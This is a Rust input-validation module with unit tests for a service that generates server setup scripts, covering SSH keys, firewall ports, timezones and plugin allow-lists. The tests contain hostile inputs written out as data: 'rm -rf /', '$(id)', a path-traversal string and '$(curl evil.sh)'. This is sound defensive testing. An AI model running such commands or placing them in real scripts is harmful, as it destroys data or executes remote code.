use base64::{engine::general_purpose::STANDARD, Engine as _};
use sha2::{Digest, Sha256};

use crate::model::{AppError, ParsedSshKey, ScriptConfig};

const RESERVED_SLUGS: &[&str] = &[
    "api",
    "admin",
    "t",
    "p",
    "healthz",
    "assets",
    "static",
    "fonts",
    "js",
    "styles",
    "favicon.svg",
    "favicon.ico",
    "robots.txt",
];

const VALID_ZSH_PLUGINS: &[&str] = &["zsh-autosuggestions", "zsh-syntax-highlighting"];

const VALID_SSH_ALGOS: &[&str] = &[
    "ssh-ed25519",
    "ssh-rsa",
    "ecdsa-sha2-nistp256",
    "ecdsa-sha2-nistp384",
    "ecdsa-sha2-nistp521",
    "sk-ssh-ed25519@openssh.com",
    "sk-ecdsa-sha2-nistp256@openssh.com",
];

/// Safely wraps arbitrary text inside POSIX single quotes.
pub fn sh_single_quote(input: &str) -> String {
    let mut out = String::with_capacity(input.len() + 2);
    out.push('\'');
    for ch in input.chars() {
        if ch == '\'' {
            out.push_str("'\\''");
        } else {
            out.push(ch);
        }
    }
    out.push('\'');
    out
}

pub fn validate_perm_slug(slug: &str) -> Result<String, AppError> {
    let normalized = slug.trim().to_ascii_lowercase();
    if normalized.len() < 2 || normalized.len() > 32 {
        return Err(AppError::BadRequest(
            "slug length must be between 2 and 32 characters".to_string(),
        ));
    }
    let bytes = normalized.as_bytes();
    if !(bytes[0].is_ascii_lowercase() || bytes[0].is_ascii_digit()) {
        return Err(AppError::BadRequest(
            "slug must start with a lowercase letter or digit".to_string(),
        ));
    }
    if !bytes
        .iter()
        .all(|b| b.is_ascii_lowercase() || b.is_ascii_digit() || *b == b'-' || *b == b'_')
    {
        return Err(AppError::BadRequest(
            "slug may only contain lowercase letters, digits, '-' and '_'".to_string(),
        ));
    }
    if RESERVED_SLUGS.contains(&normalized.as_str()) {
        return Err(AppError::BadRequest(format!(
            "slug '{normalized}' is reserved"
        )));
    }
    Ok(normalized)
}

pub fn validate_temp_slug(slug: &str) -> Result<String, AppError> {
    let normalized = slug.trim().to_ascii_lowercase();
    if normalized.len() != 8 {
        return Err(AppError::NotFound("invalid temporary script id".to_string()));
    }
    if !normalized
        .bytes()
        .all(|b| matches!(b, b'0'..=b'9' | b'a'..=b'h' | b'j'..=b'k' | b'm'..=b'n' | b'p'..=b't' | b'v'..=b'z'))
    {
        return Err(AppError::NotFound("invalid temporary script id".to_string()));
    }
    Ok(normalized)
}

pub fn validate_title_and_description(title: &str, description: &str) -> Result<(), AppError> {
    if title.chars().count() > 80 {
        return Err(AppError::BadRequest(
            "title must be 80 characters or fewer".to_string(),
        ));
    }
    if description.chars().count() > 240 {
        return Err(AppError::BadRequest(
            "description must be 240 characters or fewer".to_string(),
        ));
    }
    if title.chars().any(|c| c.is_control()) || description.chars().any(|c| c.is_control()) {
        return Err(AppError::BadRequest(
            "title and description cannot contain control characters".to_string(),
        ));
    }
    Ok(())
}

pub fn validate_ufw_port(spec: &str) -> Result<String, AppError> {
    let s = spec.trim().to_ascii_lowercase();
    let Some((port_part, proto)) = s.split_once('/') else {
        return Err(AppError::BadRequest(format!(
            "invalid UFW port '{spec}': expected '<port>/<tcp|udp>' or '<start>:<end>/<tcp|udp>'"
        )));
    };
    if proto != "tcp" && proto != "udp" {
        return Err(AppError::BadRequest(format!(
            "invalid UFW protocol in '{spec}': must be tcp or udp"
        )));
    }
    if let Some((start_s, end_s)) = port_part.split_once(':') {
        let start: u16 = start_s
            .parse()
            .map_err(|_| AppError::BadRequest(format!("invalid start port in '{spec}'")))?;
        let end: u16 = end_s
            .parse()
            .map_err(|_| AppError::BadRequest(format!("invalid end port in '{spec}'")))?;
        if start == 0 || start >= end {
            return Err(AppError::BadRequest(format!(
                "invalid UFW port range '{spec}': require 1 <= start < end <= 65535"
            )));
        }
        Ok(format!("{start}:{end}/{proto}"))
    } else {
        let port: u16 = port_part
            .parse()
            .map_err(|_| AppError::BadRequest(format!("invalid UFW port '{spec}'")))?;
        if port == 0 {
            return Err(AppError::BadRequest(format!(
                "invalid UFW port '{spec}': port must be 1..=65535"
            )));
        }
        Ok(format!("{port}/{proto}"))
    }
}

pub fn validate_timezone(tz: &str) -> Result<String, AppError> {
    let t = tz.trim();
    if t.is_empty() {
        return Ok(String::new());
    }
    if t.len() > 64 || t.contains("..") {
        return Err(AppError::BadRequest("invalid timezone length or path".to_string()));
    }
    let segments: Vec<&str> = t.split('/').collect();
    if segments.len() > 3 || segments.iter().any(|seg| seg.is_empty()) {
        return Err(AppError::BadRequest(format!("invalid timezone '{t}'")));
    }
    for seg in &segments {
        if !seg
            .bytes()
            .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'_' | b'+' | b'-'))
        {
            return Err(AppError::BadRequest(format!(
                "invalid character in timezone '{t}'"
            )));
        }
    }
    Ok(t.to_string())
}

pub fn validate_hostname(host: &str) -> Result<String, AppError> {
    let h = host.trim().to_ascii_lowercase();
    if h.is_empty() {
        return Ok(String::new());
    }
    if h.len() > 63 {
        return Err(AppError::BadRequest(
            "hostname must be 63 characters or fewer".to_string(),
        ));
    }
    let bytes = h.as_bytes();
    if !bytes[0].is_ascii_alphanumeric() || !bytes[bytes.len() - 1].is_ascii_alphanumeric() {
        return Err(AppError::BadRequest(
            "hostname must start and end with an alphanumeric character".to_string(),
        ));
    }
    if !bytes
        .iter()
        .all(|b| b.is_ascii_lowercase() || b.is_ascii_digit() || *b == b'-')
    {
        return Err(AppError::BadRequest(
            "hostname may only contain lowercase letters, digits, and '-'".to_string(),
        ));
    }
    Ok(h)
}

pub fn validate_duration(val: &str, field: &str) -> Result<String, AppError> {
    let s = val.trim().to_ascii_lowercase();
    if s.len() < 2 || s.len() > 6 {
        return Err(AppError::BadRequest(format!("invalid {field}: '{val}'")));
    }
    let (num_part, unit) = s.split_at(s.len() - 1);
    if !matches!(unit, "s" | "m" | "h" | "d" | "w") {
        return Err(AppError::BadRequest(format!(
            "invalid {field} unit: '{val}' (use s/m/h/d/w)"
        )));
    }
    let n: u32 = num_part
        .parse()
        .map_err(|_| AppError::BadRequest(format!("invalid {field} number: '{val}'")))?;
    if n == 0 || n > 99_999 {
        return Err(AppError::BadRequest(format!(
            "{field} value out of range: '{val}'"
        )));
    }
    Ok(format!("{n}{unit}"))
}

pub fn validate_node_version(ver: &str) -> Result<String, AppError> {
    let v = ver.trim();
    if v == "lts/*" {
        return Ok(v.to_string());
    }
    let parts: Vec<&str> = v.split('.').collect();
    if parts.is_empty() || parts.len() > 3 {
        return Err(AppError::BadRequest(format!(
            "invalid node_version '{ver}': use 'lts/*' or semver like '22' / '22.14.0'"
        )));
    }
    for p in &parts {
        if p.is_empty() || p.len() > 3 || !p.bytes().all(|b| b.is_ascii_digit()) {
            return Err(AppError::BadRequest(format!(
                "invalid node_version segment in '{ver}'"
            )));
        }
    }
    Ok(v.to_string())
}

pub fn parse_and_validate_ssh_key(raw: &str) -> Result<ParsedSshKey, AppError> {
    let line = raw.trim();
    if line.is_empty() {
        return Err(AppError::BadRequest("empty SSH key line".to_string()));
    }
    if line.len() > 4096 {
        return Err(AppError::BadRequest(
            "SSH public key exceeds 4096 bytes".to_string(),
        ));
    }
    if line.chars().any(|c| c.is_control()) {
        return Err(AppError::BadRequest(
            "SSH public key cannot contain control or newline characters".to_string(),
        ));
    }
    let upper = line.to_ascii_uppercase();
    if upper.contains("PRIVATE KEY") {
        return Err(AppError::BadRequest(
            "private key detected in ssh_public_keys; paste only .pub public keys".to_string(),
        ));
    }
    if line.contains("command=") || line.contains("exit 142") {
        return Err(AppError::BadRequest(
            "forced-command options (command=/exit 142) are not permitted in ssh_public_keys"
                .to_string(),
        ));
    }

    let mut parts = line.split_whitespace();
    let algo = parts
        .next()
        .ok_or_else(|| AppError::BadRequest("missing SSH key algorithm".to_string()))?;
    let b64 = parts
        .next()
        .ok_or_else(|| AppError::BadRequest("missing SSH key base64 payload".to_string()))?;
    let comment_parts: Vec<&str> = parts.collect();
    let comment = comment_parts.join(" ");

    if !VALID_SSH_ALGOS.contains(&algo) {
        return Err(AppError::BadRequest(format!(
            "unsupported SSH public key algorithm '{algo}'"
        )));
    }

    if !comment.is_empty()
        && (comment.len() > 128
            || !comment.bytes().all(|b| {
                b.is_ascii_alphanumeric()
                    || matches!(b, b'.' | b'_' | b'@' | b':' | b'/' | b'+' | b'-' | b' ')
            }))
    {
        return Err(AppError::BadRequest(
            "SSH public key comment contains disallowed characters".to_string(),
        ));
    }

    let decoded = STANDARD
        .decode(b64.as_bytes())
        .map_err(|_| AppError::BadRequest("invalid base64 in SSH public key".to_string()))?;

    // Verify OpenSSH wire format: first 4 bytes are big-endian u32 length of algorithm string
    if decoded.len() < 4 {
        return Err(AppError::BadRequest(
            "SSH public key blob is truncated".to_string(),
        ));
    }
    let wire_len = u32::from_be_bytes([decoded[0], decoded[1], decoded[2], decoded[3]]) as usize;
    if wire_len == 0 || 4 + wire_len > decoded.len() {
        return Err(AppError::BadRequest(
            "malformed OpenSSH wire-format key header".to_string(),
        ));
    }
    let wire_algo = std::str::from_utf8(&decoded[4..4 + wire_len])
        .map_err(|_| AppError::BadRequest("non-UTF8 algorithm inside SSH key blob".to_string()))?;
    if wire_algo != algo {
        return Err(AppError::BadRequest(format!(
            "SSH key header mismatch: prefix '{algo}' != blob '{wire_algo}'"
        )));
    }

    let digest = Sha256::digest(&decoded);
    let fp_b64 = base64::engine::general_purpose::STANDARD_NO_PAD.encode(digest);
    let fingerprint = format!("SHA256:{fp_b64}");

    let normalized = if comment.is_empty() {
        format!("{algo} {b64}")
    } else {
        format!("{algo} {b64} {comment}")
    };

    Ok(ParsedSshKey {
        algorithm: algo.to_string(),
        fingerprint,
        comment,
        normalized,
    })
}

pub fn validate_and_normalize_config(
    input: &ScriptConfig,
) -> Result<(ScriptConfig, Vec<ParsedSshKey>), AppError> {
    let mut cfg = input.clone();
    if cfg.schema_version == 0 {
        cfg.schema_version = crate::model::CURRENT_SCHEMA_VERSION;
    }

    let o = &mut cfg.options;
    o.timezone = validate_timezone(&o.timezone)?;
    o.hostname = validate_hostname(&o.hostname)?;

    if !matches!(o.swap_size_gb, 1 | 2 | 4) {
        return Err(AppError::BadRequest(
            "swap_size_gb must be 1, 2, or 4".to_string(),
        ));
    }
    if o.fail2ban_maxretry == 0 || o.fail2ban_maxretry > 20 {
        return Err(AppError::BadRequest(
            "fail2ban_maxretry must be between 1 and 20".to_string(),
        ));
    }
    o.fail2ban_findtime = validate_duration(&o.fail2ban_findtime, "fail2ban_findtime")?;
    o.fail2ban_bantime = validate_duration(&o.fail2ban_bantime, "fail2ban_bantime")?;

    // Strict zsh_plugins whitelist + deduplication
    let mut clean_plugins = Vec::new();
    for p in &o.zsh_plugins {
        if !VALID_ZSH_PLUGINS.contains(&p.as_str()) {
            return Err(AppError::BadRequest(format!(
                "unsupported zsh plugin '{p}'"
            )));
        }
        if !clean_plugins.contains(p) {
            clean_plugins.push(p.clone());
        }
    }
    // Always keep zsh-syntax-highlighting last as required by upstream
    clean_plugins.sort_by_key(|p| if p == "zsh-syntax-highlighting" { 1 } else { 0 });
    o.zsh_plugins = clean_plugins;

    o.node_version = validate_node_version(&o.node_version)?;

    o.conda_distro = o.conda_distro.trim().to_ascii_lowercase();
    if o.conda_distro != "miniconda" && o.conda_distro != "miniforge" {
        return Err(AppError::BadRequest(
            "conda_distro must be 'miniconda' or 'miniforge'".to_string(),
        ));
    }

    if o.ssh_port == 0 {
        return Err(AppError::BadRequest(
            "ssh_port must be between 1 and 65535".to_string(),
        ));
    }

    if o.ufw_extra_ports.len() > 20 {
        return Err(AppError::BadRequest(
            "ufw_extra_ports supports at most 20 entries".to_string(),
        ));
    }
    let mut clean_ports = Vec::with_capacity(o.ufw_extra_ports.len());
    for raw in &o.ufw_extra_ports {
        let p = validate_ufw_port(raw)?;
        if !clean_ports.contains(&p) {
            clean_ports.push(p);
        }
    }
    o.ufw_extra_ports = clean_ports;

    let non_empty_keys: Vec<&String> = o
        .ssh_public_keys
        .iter()
        .filter(|s| !s.trim().is_empty())
        .collect();
    if non_empty_keys.len() > 10 {
        return Err(AppError::BadRequest(
            "ssh_public_keys supports at most 10 keys".to_string(),
        ));
    }
    let mut parsed_keys = Vec::with_capacity(non_empty_keys.len());
    let mut clean_keys = Vec::with_capacity(non_empty_keys.len());
    for raw in non_empty_keys {
        let parsed = parse_and_validate_ssh_key(raw)?;
        if !clean_keys.contains(&parsed.normalized) {
            clean_keys.push(parsed.normalized.clone());
            parsed_keys.push(parsed);
        }
    }
    o.ssh_public_keys = clean_keys;

    Ok((cfg, parsed_keys))
}

#[cfg(test)]
mod tests {
    use super::*;

    const SAMPLE_ED25519: &str =
        "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIOMqqnkVzrm0SdG6UOoqKLsabgH5C9okWi0dh2l9GKJl root@workstation";

    #[test]
    fn validates_real_openssh_key_and_computes_exact_fingerprint() {
        let parsed = parse_and_validate_ssh_key(SAMPLE_ED25519).expect("valid ed25519 key");
        assert_eq!(parsed.algorithm, "ssh-ed25519");
        assert_eq!(
            parsed.fingerprint,
            "SHA256:+DiY3wvvV6TuJJhbpZisF/zLDA0zPMSvHdkr4UvCOqU"
        );
        assert_eq!(parsed.comment, "root@workstation");
    }

    #[test]
    fn rejects_private_key_and_injection_attempts() {
        assert!(parse_and_validate_ssh_key("-----BEGIN OPENSSH PRIVATE KEY-----").is_err());
        assert!(parse_and_validate_ssh_key(&format!("{SAMPLE_ED25519}; rm -rf /")).is_err());
        assert!(parse_and_validate_ssh_key(&format!("{SAMPLE_ED25519}\n$(id)")).is_err());
        assert!(parse_and_validate_ssh_key(&format!("command=\"exit 142\" {SAMPLE_ED25519}")).is_err());
    }

    #[test]
    fn rejects_reserved_and_invalid_slugs() {
        assert!(validate_perm_slug("api").is_err());
        assert!(validate_perm_slug("t").is_err());
        assert!(validate_perm_slug("-bad").is_err());
        assert!(validate_perm_slug("a").is_err());
        assert_eq!(validate_perm_slug("My-Box_1").unwrap(), "my-box_1");
    }

    #[test]
    fn validates_ufw_ports_and_ranges() {
        assert_eq!(validate_ufw_port("443/TCP").unwrap(), "443/tcp");
        assert_eq!(validate_ufw_port("8000:8100/udp").unwrap(), "8000:8100/udp");
        assert!(validate_ufw_port("8100:8000/tcp").is_err());
        assert!(validate_ufw_port("0/tcp").is_err());
        assert!(validate_ufw_port("70000/tcp").is_err());
        assert!(validate_ufw_port("80/tcp; id").is_err());
    }

    #[test]
    fn validates_three_segment_timezones_and_rejects_traversal() {
        assert_eq!(
            validate_timezone("America/Argentina/Buenos_Aires").unwrap(),
            "America/Argentina/Buenos_Aires"
        );
        assert_eq!(validate_timezone("").unwrap(), "");
        assert!(validate_timezone("../../etc/passwd").is_err());
        assert!(validate_timezone("Asia/Shanghai;id").is_err());
    }

    #[test]
    fn validates_zsh_plugins_and_orders_syntax_highlighting_last() {
        let mut cfg = ScriptConfig::default();
        cfg.options.zsh_plugins = vec![
            "zsh-syntax-highlighting".to_string(),
            "zsh-autosuggestions".to_string(),
        ];
        let (norm, _) = validate_and_normalize_config(&cfg).unwrap();
        assert_eq!(
            norm.options.zsh_plugins,
            vec!["zsh-autosuggestions", "zsh-syntax-highlighting"]
        );

        cfg.options.zsh_plugins = vec!["$(curl evil.sh)".to_string()];
        assert!(validate_and_normalize_config(&cfg).is_err());
    }
}
